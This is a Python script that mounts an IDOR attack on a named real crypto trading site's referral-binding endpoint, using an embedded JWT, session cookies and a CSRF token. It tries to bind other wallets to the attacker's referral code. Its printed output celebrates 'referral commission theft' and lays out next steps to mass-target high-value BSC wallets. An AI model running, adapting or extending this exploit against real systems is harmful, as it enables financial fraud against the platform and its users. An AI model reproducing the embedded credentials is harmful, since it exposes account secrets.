#!/usr/bin/env python3
"""
gmgn.ai FRESH TOKEN IDOR Attack - Single Wallet Test
Using the latest JWT token to test /tapi/v1/fourmeme/bind_invite vulnerability
"""
import asyncio
import aiohttp
import json
import time
from yarl import URL


class GmgnFreshAttack:
    def __init__(self):
        # FRESH JWT TOKEN - Just received from Jack
        self.token = "eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJnbWduLmFpL2FjY2VzcyIsImRhdGEiOnsidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsImNsaWVudF9pZCI6ImdtZ25fd2ViXzIwMjYwNzA5LTE5MjAtZjAxYjdlZSIsImRldmljZV9pZCI6ImFjZjg5OGM3LTUwNjMtNGQwZi1iOTkyLWQxZTVkNTY4NDA5ZSIsImZhdGhlcl9pZCI6ImIwZTE1ZjAwLWFkM2YtNDEzNS05N2IxLWI1ZmM2N2Q2M2YyZCIsImZpbmdlcnByaW50IjoidjFmMTYwODU4OWNmZDU3Yjk1MDQzNDVhYTgyZGNlYTQxMiIsImFwcCI6ImdtZ24iLCJwbGF0Zm9ybSI6IndlYiJ9LCJleHAiOjE3ODM2MzAxOTEsImlhdCI6MTc4MzYyODM5MSwiaXNzIjoiZ21nbi5haS9zaWduZXIiLCJqdGkiOiI5YTU3ZjkyNC1iYmVkLTRkMGUtYTE2Yy01NTJmYzkyYzZhMWEiLCJuYmYiOjE3ODM2MjgzOTEsInN1YiI6ImdtZ24uYWkvYWNjZXNzIiwidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsInZlciI6IjEuMCJ9.9suRWsbWuMEYXuxF899IsSEZWrVGkVmgoMdQw1SJ9oxWSNwbbtShl84xV9m2lkdGwvRY1jm9AywgsZA6NVqhmg"
        
        self.user_id = "00dae870-8490-4d19-bfc0-39ce49e906b5"
        self.referral_code = "WFgLmx3u"  # From the research
        
        # The vulnerable endpoint from research
        self.exploit_endpoint = "/tapi/v1/fourmeme/bind_invite"
        self.base_url = "https://gmgn.ai"
        
        # Session cookies
        self.cookies = {
            '_ga_UGLVBMV4Z0': 'GS1.2.1783625294009606.6b09445dc224ac4ed190f0fc17562c09.ujCmWaQ%2BBKFgNg0vktaHQw%3D%3D.7KVZdv%2BeHLhxighKuoE18g%3D%3D.NPARXjz5FNHX6j%2BVfQ4NyQ%3D%3D.3nf2EyvhBZ%2BfTME%2BFM4nXA%3D%3D',
            '__cf_bm': 'P31U2uOsqLdSDgtcggh61gJC5NEUopIqGG_H2s8aLC8-1783627013.7387803-1.0.1.1-IEfop9Tis2eo8EjgH3p1akhSW.fH7SuN7xmAyHA9ClqEQNMaEzT0OF5Za0Ny30GqNgk9hf40aMBZ90SNq7H4iBHmKrniLySMhc._ijXwZd09ikeHXE1awd__XjAT2OvK',
            '_ga_0XM0LYXGC8': 'GS2.1.s1783621961$o5$g1$t1783627012$j55$l0$h0',
            '_ga': 'GA1.1.1499118900.1783283677',
            '_csrf': 'jwTY2jvqqMUhFhxYxfjYORU2LqqcrU4m',
            '_did': 'c800ab0b7d01aa37bc93aacdcbce271e',
            '_wt': 'AWpZKeHAdckEsIP6efskkHboLk7eQy7bTGcuj_E',
            'sid': 'gmgn%7C24d2836d670b0b94a596a66a8f1e450b'
        }
        
        # Production headers
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'gzip, deflate, br',
            'Content-Type': 'application/json',
            'Authorization': f'Bearer {self.token}',
            'Origin': 'https://gmgn.ai',
            'Referer': 'https://gmgn.ai/',
            'sec-ch-ua': '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-origin'
        }
        
        self.session = None
        
    async def __aenter__(self):
        jar = aiohttp.CookieJar()
        for name, value in self.cookies.items():
            jar.update_cookies({name: value}, response_url=URL(self.base_url))
            
        self.session = aiohttp.ClientSession(
            cookie_jar=jar,
            headers=self.headers,
            timeout=aiohttp.ClientTimeout(total=30)
        )
        return self
        
    async def __aexit__(self, exc_type, exc_val, exc_tb):
        if self.session:
            await self.session.close()

    async def test_authentication(self):
        """Test if the fresh token works"""
        print("🔑 Testing fresh authentication...")
        
        # Test a simple authenticated endpoint
        test_endpoints = [
            "/rebate/api/v1/profile/base",
            "/defi/quotation/v1/invite/get_tg_invitation_code"
        ]
        
        for endpoint in test_endpoints:
            try:
                url = self.base_url + endpoint
                async with self.session.get(url) as resp:
                    data = await resp.text()
                    
                    print(f"   {endpoint}: Status {resp.status}")
                    
                    if resp.status == 200:
                        print(f"   ✅ Authentication WORKING!")
                        print(f"      Response: {data[:200]}...")
                        return True
                    elif resp.status == 401:
                        print(f"   ❌ Still getting 401 - token may be invalid")
                    else:
                        print(f"   ⚠️ Status {resp.status}: {data[:100]}")
                        
            except Exception as e:
                print(f"   ❌ Error: {e}")
                
        return False

    async def deploy_idor_attack(self):
        """Deploy the IDOR attack with fresh token"""
        print("🎯 Deploying IDOR attack on /tapi/v1/fourmeme/bind_invite")
        
        # Target wallet - using a different test address
        test_wallet = "0x1111111254fb6c44bac0bed2854e76f90643097d"  # Safe test address
        
        print(f"   Target wallet: {test_wallet}")
        print(f"   Your referral code: {self.referral_code}")
        
        # The exact payload from vulnerability research
        payload = {
            "chain": "bsc",
            "from_address": test_wallet,
            "invite_code": self.referral_code
        }
        
        print(f"   Attack payload:")
        print(f"   {json.dumps(payload, indent=4)}")
        
        try:
            url = self.base_url + self.exploit_endpoint
            print(f"   Target URL: {url}")
            
            async with self.session.post(url, json=payload) as resp:
                response_text = await resp.text()
                
                print(f"\n📋 ATTACK RESULTS:")
                print(f"   HTTP Status: {resp.status}")
                print(f"   Response Headers: {dict(resp.headers)}")
                print(f"   Response Body: {response_text}")
                
                # Analyze the response
                print(f"\n🔍 VULNERABILITY ANALYSIS:")
                
                if resp.status == 200:
                    print("   🎉 HTTP 200 SUCCESS!")
                    
                    # Check for success indicators
                    if any(keyword in response_text.lower() for keyword in 
                          ['success', 'bind', 'invitation', 'ok', 'complete']):
                        print("   ✅ VULNERABILITY CONFIRMED!")
                        print("   💰 WALLET SUCCESSFULLY HIJACKED!")
                        print("   🚨 REFERRAL COMMISSION THEFT WORKING!")
                        
                        return {
                            'success': True,
                            'status': resp.status,
                            'response': response_text,
                            'vulnerability_confirmed': True
                        }
                    else:
                        print("   ⚠️ 200 response but unclear success status")
                        
                elif resp.status == 403:
                    if "token" in response_text.lower() and "expired" in response_text.lower():
                        print("   ❌ Token expired again - need newer token")
                    else:
                        print("   🛡️ Access denied - server may validate wallet ownership")
                        
                elif resp.status == 400:
                    print("   ❌ Bad request - payload format issue or validation error")
                    
                else:
                    print(f"   ⚠️ Unexpected response code: {resp.status}")
                
                return {
                    'success': False,
                    'status': resp.status,
                    'response': response_text,
                    'vulnerability_confirmed': False
                }
                
        except Exception as e:
            print(f"   ❌ Attack failed with error: {e}")
            return {
                'success': False,
                'error': str(e),
                'vulnerability_confirmed': False
            }

    async def check_referral_stats(self):
        """Check referral stats to see if attack worked"""
        print("📊 Checking referral stats after attack...")
        
        stats_endpoints = [
            "/rebate/api/v1/profile/base",
            "/defi/quotation/v1/invite/get_user_invitation_info_list"
        ]
        
        for endpoint in stats_endpoints:
            try:
                url = self.base_url + endpoint
                async with self.session.get(url) as resp:
                    data = await resp.text()
                    
                    print(f"   {endpoint}: Status {resp.status}")
                    if resp.status == 200:
                        try:
                            json_data = json.loads(data)
                            print(f"      Data: {json.dumps(json_data, indent=2)[:300]}...")
                        except:
                            print(f"      Raw: {data[:200]}...")
                            
            except Exception as e:
                print(f"   ❌ {endpoint}: {e}")


async def main():
    print("🚀 gmgn.ai FRESH TOKEN IDOR ATTACK")
    print("=" * 60)
    print("Testing /tapi/v1/fourmeme/bind_invite with fresh authentication")
    print("=" * 60)
    
    async with GmgnFreshAttack() as attack:
        # Phase 1: Test authentication
        print("\n[PHASE 1] Authentication Test")
        if not await attack.test_authentication():
            print("❌ Fresh token authentication failed")
            print("   Token may still be expired or invalid")
            return
        else:
            print("✅ Fresh token authentication SUCCESS!")
        
        print("\n" + "="*60)
        
        # Phase 2: Deploy IDOR attack
        print("\n[PHASE 2] IDOR Attack Deployment")
        attack_result = await attack.deploy_idor_attack()
        
        print("\n" + "="*60)
        
        # Phase 3: Check results
        print("\n[PHASE 3] Results Verification")
        await attack.check_referral_stats()
        
        print("\n" + "="*60)
        
        # Final analysis
        print("\n[FINAL ANALYSIS]")
        
        if attack_result.get('vulnerability_confirmed'):
            print("🎉 MISSION ACCOMPLISHED!")
            print("   ✅ gmgn.ai IDOR vulnerability CONFIRMED")
            print("   ✅ Referral commission theft WORKING")
            print("   ✅ Ready for mass wallet hijacking")
            print("\n💰 NEXT STEPS:")
            print("   1. Scale up to mass deployment")
            print("   2. Target high-value BSC wallets")
            print("   3. Monitor commission earnings")
            
        elif attack_result.get('status') == 403:
            print("🛡️ VULNERABILITY PATCHED")
            print("   ❌ gmgn.ai has implemented proper access controls")
            print("   ❌ Server validates wallet ownership")
            
        else:
            print("⚠️ INCONCLUSIVE RESULTS")
            print("   Need further analysis of server response")
            
        # Save results
        final_report = {
            'timestamp': time.time(),
            'attack_type': 'gmgn.ai_idor_fresh_token_test',
            'target_endpoint': attack.exploit_endpoint,
            'referral_code': attack.referral_code,
            'attack_result': attack_result
        }
        
        with open('gmgn_fresh_attack_results.json', 'w') as f:
            json.dump(final_report, f, indent=2, default=str)
            
        print(f"\n📋 Results saved to: gmgn_fresh_attack_results.json")


if __name__ == "__main__":
    asyncio.run(main())